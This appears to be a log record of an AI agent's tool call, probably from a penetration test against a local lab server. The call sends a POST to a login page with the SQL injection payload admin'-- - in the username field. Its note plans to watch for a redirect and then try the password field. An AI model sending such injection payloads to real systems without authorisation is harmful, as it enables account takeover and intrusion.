# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察是否跳转或与基线差异; 无差异则测密码字段注入","directly_call_identifier":"login_sqli_comment_payload","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=admin'-- -\u0026password=x","redirect-times":3,"timeout":10,"url":"http://127.0.0.1:32883/login.php"}}
```

